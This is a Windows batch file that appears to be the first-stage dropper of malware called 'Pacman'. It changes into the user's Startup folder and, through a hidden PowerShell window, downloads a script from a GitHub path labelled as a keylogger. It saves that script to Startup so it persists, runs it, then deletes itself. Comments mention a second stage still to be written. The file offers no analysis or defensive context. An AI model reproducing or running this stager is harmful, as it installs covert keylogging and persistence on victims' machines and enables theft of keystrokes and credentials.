@echo off
@REM inutal stager for Pacman
@REM created by: LAG

@REM variables
set "INITIALPATH=%cd%"
set "STARTUP=C:\Users\%username%\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup"
@REM move into startup directoty
cd "%STARTUP%"

@REM TODO: build out stage two
@REM write payloads to startup
powershell powershell.exe -windowstyle hidden "Invoke-WebRequest -Uri 'https://raw.githubusercontent.com/zxailfelsmvf-glitch/AK01-Pacman/refs/heads/main/keylogger-pwsh/p.ps1' -OutFile 'wget.cmd'"
@REM run payload
powershell ./wget.cmd 
@REM powershell Start-Process cmd.exe -windowstyle hidden "%STARTUP%\stage2.cmd"
@REM cd back into intal Location
cd "%INITIALPATH%"
del inital.cmd

